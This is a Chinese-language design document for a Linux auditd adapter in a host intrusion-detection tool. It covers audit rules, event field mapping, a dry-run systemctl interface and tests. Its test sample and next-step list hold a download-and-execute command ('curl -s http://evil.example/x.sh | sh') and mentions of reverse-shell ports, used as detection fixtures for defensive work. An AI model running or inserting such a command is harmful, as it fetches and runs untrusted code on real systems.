# Linux 适配器（P1 / Tier 1 目标）

> 状态：**解析逻辑已用内置真实格式样例验证**；**真实采集待 Ubuntu 机器验证**。
> 本机是 Windows，`verify()` 返回 `available=False` 是预期结果，不是失败（见第 8 节）。
> 定级依据见 [`docs/跨平台改造方案.md`](../跨平台改造方案.md) 第 4 节；P0 抽核见
> [`docs/platforms/parity.md`](parity.md)。

## 0. 一句话结论

Linux 侧用 **auditd** 作为数据源：`adapters/linux/auditd.py` 把 audit 记录聚合成
`core.models.Event`，`adapters/linux/adapter.py` 提供 `collect / act / verify`。
规则引擎不感知 auditd——`core.rules.evaluate()` 吃的是标准事件，因此在 Windows CI 上
也能对 Linux 样例跑通规则命中。

**Tier 1 的边界（先说不承诺的）**：

| Tier 1 应具备 | 当前 P1 实现 | 说明 |
| :--- | :--- | :--- |
| 采集 | ✅ 解析 auditd（SYSCALL/EXECVE/PATH/CWD/PROCTITLE/SOCKADDR/CONNECT） | 真实采集待 Ubuntu 验证 |
| 规则 | ✅ 复用 `core/rules.py`（R1/R2/R3/R6/R16 子集） | 依赖字段映射完整度 |
| 白名单 | ✅ `core/policy.py` 可直接读 `immune-tolerance.json`；适配器给写入**建议** | 不自动落盘 |
| 动作 | ⚠️ `act()` **只生成 systemctl 命令，干跑不执行** | 需人工确认后执行 |
| 自愈 | ❌ 未实现（systemd 服务/任务待后续阶段） | P1 剩余工作 |
| 控制台 | ⚠️ 可复用 `web/console.py`，Linux 路径适配未做 | 后续阶段 |
| 测试 | ✅ 55 项适配器单测（见第 9 节） | 任何平台可跑 |
| **不承诺** | **内核态阻断、抗 root 级对抗、自动处置** | 与方案一致 |

## 1. 数据源与审计规则

auditd 默认把原始记录写到 `/var/log/audit/audit.log`；`ausearch -i` 会做字段解释
（引号、端口/地址解释等）。适配器同时兼容两种文本：RAW 行与 `ausearch -i` 行。

建议先加载最小规则集（`/etc/audit/rules.d/aegis.rules`）：

```bash
## ---- 进程创建（execve）----
-a always,exit -F arch=b64 -S execve -k aegis_exec
-a always,exit -F arch=b32 -S execve -k aegis_exec

## ---- 网络外联（connect）----
-a always,exit -F arch=b64 -S connect -k aegis_net

## ---- 文件创建/写入（openat/creat 等）----
-a always,exit -F arch=b64 -S openat,open,creat -k aegis_file

## ---- 关键文件篡改（更贴近主机的落地规则）----
-w /etc/passwd -p wa -k aegis_identity
-w /etc/sudoers -p wa -k aegis_identity
-w /etc/cron.d/ -p wa -k aegis_cron

## ---- 进程访问/注入相关（可选，成本较高）----
-a always,exit -F arch=b64 -S ptrace -k aegis_ptrace
```

加载并确认：

```bash
sudo augenrules --load
sudo auditctl -l | head -n 20
sudo ausearch -k aegis_exec -ts recent -i | head -n 40
```

> ⚠️ 规则里写了 `-F arch=b64` 时，请 **同时** 补 b32 规则，否则 32 位进程会静默漏采。
> 规则未配置时 `collect()` 仍能读日志，但很可能只读到登录/服务类记录，采不到 execve/connect。

## 2. 字段映射表（auditd → `core.models.Event`）

| auditd 记录 / 字段 | 标准事件字段 | 处理方式 |
| :--- | :--- | :--- |
| `msg=audit(<epoch>:<serial>)` | `raw_id`（`<epoch>:<serial>`） | 同一 msg id 的多条记录聚合成一个事件 |
| `node=<host>`（可选） | `host` | 优先于适配器 host；无则用本机主机名 |
| `SYSCALL.comm` | `process.name` | 十六进制编码时自动解码 |
| `SYSCALL.exe` | `process.path` | 同上；进程 `image` 属性取 path |
| `SYSCALL.pid` / `ppid` | `process.pid` / `process.ppid`、`parent.pid` | 父进程名字未回溯，只有 pid |
| `EXECVE.a0..aN` | `process.command_line` | 按下标排序拼接；含空格/特殊字符的参数用 `shlex.quote` 包裹；逐个 hex 解码 |
| `PROCTITLE.proctitle` | `process.command_line`（回退） | EXECVE 缺失时使用；hex 中 NUL 视为空格 |
| `PATH.name` | `target.path` | 多个 PATH 时优先 `nametype=CREATE`，否则取第一个有效值 |
| `PATH.nametype` / `inode` | `target.nametype` / `target.inode` | 原样保留（字符串） |
| `SOCKADDR.saddr` / `CONNECT.saddr` | `target.host` / `target.port` / `target.family` | 支持原始 hex blob 与 `ausearch -i` 的 `{ saddr_fam=... laddr=... lport=... }`；原值保留在 `target.saddr` |
| `SYSCALL.syscall` / `success` | `target.syscall` / `target.success` | 便于取证与后续规则扩展 |
| （固定） | `os='linux'`、`raw_source='auditd:SYSCALL'` | `raw_source` 取事件的首条主记录类型 |

事件类型映射（`event_type`）：

| auditd 特征 | `event_type` |
| :--- | :--- |
| `syscall=execve/execveat`（或仅 EXECVE 记录） | `process_create` |
| `syscall=connect`（或仅 SOCKADDR/CONNECT 记录） | `network_connect` |
| `syscall=ptrace/process_vm_readv/...` | `process_access` |
| 任一 PATH 记录 `nametype=CREATE` | `file_create` |
| 其它（`open` 读、`rename` 等） | `other` |

> Linux 没有 Windows 注册表，因此 `registry_write` 在 Linux 侧不会出现（R16 不会被触发）。

时间：auditd 时间戳是 **epoch 秒**，适配器输出 **UTC ISO8601**（如
`2023-11-14T22:13:20.123+00:00`），保证不同机器/时区下比对结果一致。

## 3. 十六进制编码（为什么需要 `decode_hex`）

auditd 遇到空格、引号、非可打印字符时会把字段整体编码成 hex。适配器支持三种写法：

| 写法 | 例子 | 解码结果 |
| :--- | :--- | :--- |
| auditd 原生裸 hex | `comm=62617368` | `bash` |
| `0x` 前缀（测试/人工可用） | `a2=0x6375726C` | `curl` |
| `ausearch -i` 引号形式 | `comm="62617368"` | `bash` |

启发式：**裸 hex 只有在解码结果是可打印 UTF-8 文本时才采用**，避免把普通参数
（`abcd`、`1234`、`hello`）误解码；`0x` 前缀与引号形式按明确意图解码。
公共函数：`auditd.decode_hex()`、`auditd.decode_proctitle()`。

## 4. 安装步骤（发行版差异）

### Ubuntu / Debian

```bash
sudo apt update
sudo apt install -y auditd audispd-plugins
sudo systemctl enable --now auditd
# 写规则（见第 1 节）后加载
sudo augenrules --load
sudo auditctl -l | head
```

### RHEL / CentOS Stream / Rocky / AlmaLinux

```bash
sudo dnf install -y audit
sudo systemctl enable --now auditd
# 把规则文件放进 /etc/audit/rules.d/ 后加载
sudo augenrules --load
sudo auditctl -l | head
```

差异与坑：

| 项 | Ubuntu/Debian | RHEL 系 |
| :--- | :--- | :--- |
| 包名 | `auditd`（`auditd` 服务 + `audispd-plugins`） | `audit`（二进制仍是 auditctl/auditd） |
| 服务控制 | `systemctl restart auditd` 可用 | 部分版本 **`systemctl restart auditd` 会被拒**，需 `service auditd restart` |
| 规则加载 | `augenrules --load` 或 `auditctl -R` | 同上 |
| 日志路径 | `/var/log/audit/audit.log` | 同上 |
| 备份注意 | 修改规则前先 `auditctl -l > /tmp/rules.bak` | 同上 |

## 5. 在真实 Ubuntu 上取一份样例（一行命令）

```bash
sudo ausearch -ts today -i > /tmp/aegis-audit-sample.log
```

（只要某个规则的事件：`sudo ausearch -ts recent -k aegis_exec -i > /tmp/aegis-audit-sample.log`。
只想要原始格式：`sudo cat /var/log/audit/audit.log > /tmp/aegis-audit-raw.log`。）

把该文件拷回开发机后可直接用适配器回放（解析不需要 Linux）：

```python
import json
from adapters.linux import LinuxAdapter
from core import rules

adapter = LinuxAdapter()
events = adapter.collect(r'C:\Ops\samples\aegis-audit-sample.log')
print('解析事件数：', len(events))
for alert in rules.evaluate_all(events):
    print(alert.rule, alert.rule_name, alert.cmdline or alert.target)
```

解析结果也可以落成标准事件 jsonl，交给现有 CLI 复用（无需改 core）：

```python
import json
with open('linux-events.jsonl', 'w', encoding='utf-8') as handle:
    for event in events:
        handle.write(json.dumps(event.to_dict(), ensure_ascii=False) + '\n')
# 然后在仓库根目录：
#   python -m core.cli detect --events linux-events.jsonl   （有告警时退出码为 2）
```

## 6. 适配器接口

```python
from adapters.linux import LinuxAdapter

adapter = LinuxAdapter(log_path='/var/log/audit/audit.log', host=None)

adapter.verify()
# {'available': bool, 'source': 'auditd', 'note': str, 'os': 'linux',
#  'auditctl': '/usr/sbin/auditctl' | None, 'ausearch': ...,
#  'journalctl': ..., 'log_path': ..., 'log_exists': bool}

events = adapter.collect()                  # 默认日志 → journalctl 回退
events = adapter.collect('/tmp/audit.log')  # 指定文件
events = adapter.collect('-')               # 从 stdin 读（ausearch -i 管道）

adapter.act('stop_service', {'unit': 'nginx.service'})
# {'action': 'stop_service', 'dry_run': True,
#  'commands': ['systemctl stop nginx.service'], 'note': '干跑：...'}
```

`collect()` 的优先级：显式 `path` → `log_path`（存在时）→ `journalctl -t audit`。
任一步失败都返回空列表并写入 `adapter.last_error`，不抛异常（便于常驻采集器连续运行）。
显式传入的路径不存在时**不会**静默回退到 journalctl（避免"以为在读文件"）。

`journalctl` 回退仅在发行版把 audit 事件转发到 journald 时有意义；大多数 Ubuntu
默认配置直接写 `/var/log/audit/audit.log`，此时用 `log_path` 即可。

## 7. `act()` 干跑与安全边界

| 动作（含别名） | 生成命令 | 是否执行 |
| :--- | :--- | :--- |
| `stop_service` / `stop` / `systemctl_stop` | `systemctl stop <unit>` | **否** |
| `start_service` / `start` / `systemctl_start` | `systemctl start <unit>` | **否** |
| `restart_service` / `restart` | `systemctl restart <unit>` | **否** |
| `whitelist` / `add_tolerance` / `tolerate` | 无命令，返回 `suggestion`（可写入 `immune-tolerance.json` 的结构） | **否** |

- 单元名只允许 `字母/数字/_.@:-`，含 shell 元字符直接拒绝生成命令。
- 未知动作返回空 `commands` + `supported` 列表，不抛异常。
- 白名单**不自动落盘**：建议人工确认后合并进 `computer/immune-tolerance.json`（`core.policy`
  读取同一结构，Windows/Linux 共用，这正是抽核的价值）。
- 本适配器不 import 特权接口、不调用 `systemctl`；`act()` 里连 `subprocess` 都不会碰
  （有单测用 mock 断言）。

**为什么刻意干跑**：Tier 1 的"自动处置"必须建立在真实环境验证过的规则集之上；
P1 阶段先保证"采集与判定正确"，处置留给下一阶段与运维确认，避免误杀业务服务。

## 8. `verify()` 的预期结果

| 机器 | `available` | 说明 |
| :--- | :--- | :--- |
| Ubuntu（已装 auditd） | `True` | `note` 列出 auditctl/ausearch/日志路径 |
| Ubuntu（未装/规则缺失） | `False` | `note` 提示安装 auditd |
| Windows 开发机 | `False` | **预期结果**：本机没有 auditd；解析逻辑仍可离线验证 |

测试断言的是**结构**（键齐全、类型正确、`source='auditd'`）而不是 `available=True`，
所以同一套测试在 Windows CI 与 Ubuntu runner 上都能通过。

## 9. 样例 digest 与测试

内置样例（`tests/test_adapter_linux.py`，5 行，`ausearch -i` 风格）：

```text
type=SYSCALL msg=audit(1700000000.123:456): arch=x86_64 syscall=execve success=yes exit=0 a0=0x55d0 a1=0x55d8 a2=0x55e0 a3=0x0 items=2 ppid=1000 pid=1234 auid=1000 uid=1000 gid=1000 comm="bash" exe="/usr/bin/bash" key="aegis_exec"
type=EXECVE msg=audit(1700000000.123:456): argc=3 a0="bash" a1="-c" a2="curl -s http://evil.example/x.sh | sh"
type=PATH msg=audit(1700000000.123:456): item=0 name="/usr/bin/bash" inode=1234 dev=fd:00 mode=0100755 nametype=NORMAL
type=CWD msg=audit(1700000000.123:456): cwd="/root"
type=PROCTITLE msg=audit(1700000000.123:456): proctitle=62617368002d63006375726c202d7320687474703a2f2f6576696c2e6578616d706c652f782e7368207c207368
```

- 样例 digest（sha256，UTF-8、`\n` 连接）：`eaaf8053ad0b390ab990b7ea8c9668f1ab1691b14d36d77eb19b659efdb5ae25`
- 解析结果：1 个 `Event`，`event_type=process_create`，`process={name: bash, path: /usr/bin/bash, pid: 1234, ppid: 1000}`，
  `command_line="bash -c 'curl -s http://evil.example/x.sh | sh'"`，`target.path=/usr/bin/bash`，
  `ts=2023-11-14T22:13:20.123+00:00`，`raw_source=auditd:SYSCALL`。
- 规则命中：`core.rules.evaluate()` → **R3（下载并执行）**；网络样例（CONNECT，端口 4444）
  → **R6（非常规端口外联）**。两条都在测试里断言，满足 P1"真实样例至少命中 1 条规则"。

测试文件：`tests/test_adapter_linux.py`，**55 项**：

| 分组 | 覆盖 |
| :--- | :--- |
| `DecodeHexTest` | 裸 hex / 0x 前缀 / 引号 hex / 非文本不误解码 / PROCTITLE |
| `ParseSockaddrTest` | IPv4、端口、IPv6、ausearch -i 解释形式、AF_UNIX、垃圾输入 |
| `ParseLineTest` | 单行解析、node= 前缀、错行/空行跳过、TYPE 缺失容错、带空格引号值 |
| `ParseEventsTest` | 真实样例 → Event、EXECVE 合并、hex 参数、PROCTITLE 回退、PATH→target、file_create、CONNECT/SOCKADDR、穿插聚合、SYSCALL 缺失容错、ISO 时间、node 优先 |
| `RulesHitTest` | 真实样例命中 R3、连接命中 R6、常见端口不误报 |
| `LinuxAdapterTest` | collect（文件/stdin/缺文件/default）、verify 结构、act 干跑（stop/start/restart/whitelist/非法单元/未知动作/mock 断言不执行） |

运行方式（仓库根目录）：

```bash
# 只跑 Linux 适配器
python -m unittest tests.test_adapter_linux -v
# 整套（Windows/Linux 适配器 + core，任何平台）
python -m unittest discover -s tests -p "test_*.py"
```

## 10. 未验证 / 已知限制（诚实清单）

| 项目 | 状态 | 说明 |
| :--- | :--- | :--- |
| 真实 auditd 采集 | ❌ 未验证（本机 Windows） | 解析逻辑仅用内置样例验证；需 Ubuntu 22.04 实机按第 5 节回放 |
| `journalctl` 回退 | ❌ 未验证 | 需要 Linux 且 audit 事件转发到 journald |
| IPv6 `saddr` | ⚠️ 尽力而为 | 按 `struct sockaddr_in6` 布局（偏移 8 取 16 字节）推断，未在真实 IPv6 环境核对 |
| `ausearch -i` 的 `{ saddr_fam=... }` | ⚠️ 按公开格式实现 | 不同 audit 版本的展示细节可能不同；原值保留在 `target.saddr` |
| 父进程名 | ⚠️ 只有 pid | 未做 `pid → 进程名` 回溯；对 R1（父进程是办公软件）这类规则，Linux 侧暂无等价场景 |
| `comm` 长度 | ⚠️ 内核截断 15 字符 | 进程名可能被截断，判定请优先用 `process.path` |
| 自动处置 | ❌ 未实现 | `act()` 干跑；systemd 服务/自愈属 P1 剩余 |
| `/proc` 采集、eBPF | ❌ 未实现 | 方案里的 P1 增量，非本次范围 |
| ENRICHED 日志格式 | ❌ 不支持 | 只支持 RAW / `ausearch` 文本；`--log_format=ENRICHED` 需另写解析器 |
| 攻击者停用 auditd | ⚠️ 结构限制 | Tier 1 依赖 auditd 存活；不承诺抗 root 级对抗 |

## 11. 下一步（P1 验收硬标准）

方案对 P1 的验收要求是"Ubuntu 22.04 上：采集 > 0、命中 1 条真实告警、白名单生效、可自愈"。
当前已完成前半段的**可离线验证部分**，剩余：

1. Ubuntu 22.04 实机：按第 4/5 节装 auditd、加载规则、`collect()` 回放并统计事件数；
2. 用真实攻击样例（`curl http://... | sh`、连接 4444/31337）确认 R3/R6 告警落库；
3. 接入 `core.policy` 白名单做压制验证（同一 `immune-tolerance.json`）；
4. `act()` 从干跑升级为可选执行（需人工确认开关 + 回执链 `core.receipts` 记录）；
5. systemd 服务化 + 自愈 + 控制台 Linux 路径适配，补齐 Tier 1 全项。

## 实测坑：非交互式 shell 下 `ausearch` 会读 stdin

2026-11-07 在 Ubuntu 22.04.5（auditd 3.0.7）实测：
`ausearch -ts recent -k aegis_exec` 在 SSH 非交互式会话里返回 **0 行**（它把 stdin 当成输入），
显式指定日志文件才正常：

```bash
sudo ausearch -if /var/log/audit/audit.log -k aegis_exec -i > /tmp/aegis-audit-sample.log
```

另外：`EXECVE` 记录**不带 key**，只用 `grep 'key="aegis_exec"'` 抽行会丢掉命令参数，
必须用 `ausearch`（它会带上同 msg id 的全部记录）。这两点已写进本文件，避免复现。

## 自愈（systemd）：`adapters/linux/selfheal.py`

```bash
# 干跑（默认）：只报告会执行什么
python3 -m core.cli heal --unit nginx.service --json

# 真执行：必须双重确认
python3 -m core.cli heal --unit nginx.service --execute --confirm EXECUTE
```

| 安全约束 | 说明 |
| :--- | :--- |
| 默认干跑 | `dry_run=True`；干跑**不会**改变服务状态（真机已验证） |
| 双重确认 | `--execute` + `--confirm EXECUTE` |
| unit 白名单 | 正则 + 拒绝系统关键单元（ssh/dbus/systemd-*） |
| 执行方式 | 参数数组、`shell=False`、10 秒超时、最多重试 3 次 |
| 结果结构 | `HealResult(unit, action, before, after, commands, ok, note)` → 可写 AI-CAP 回执 |

**真机验证**：Ubuntu 22.04 上自建 `aegis-demo.service` → 停掉 → 干跑（状态不变）→ 真执行（
inactive → active），详见 [linux-verification.md](linux-verification.md) A-2 节。

## journalctl 回退（`-o export` + 重建）

`auditd` 未运行或日志不可读时，适配器回退到 journald。**必须用 `-o export`**：

```bash
journalctl -q --no-pager -o export -t audit -n 200
```

journald 的 audit 记录是字段块（`_AUDIT_TYPE_NAME` / `_AUDIT_ID` / `__REALTIME_TIMESTAMP` / `MESSAGE`），
适配器用 `journal_export_to_audit_lines()` 重建成与 `/var/log/audit/audit.log` 相同的行：

```
type=SYSCALL msg=audit(1794023718.078216:1304309): arch=... syscall=59 ...
```

原因：`journalctl -t audit` 的默认 short 格式带 `Nov 07 11:00:00 host audit: ` 前缀，
`auditd.parse_line()` 无法识别（修复前回退恒为 0 条）。真机验证：默认上限 1000 条事件、267 process_create、12 条 R3。
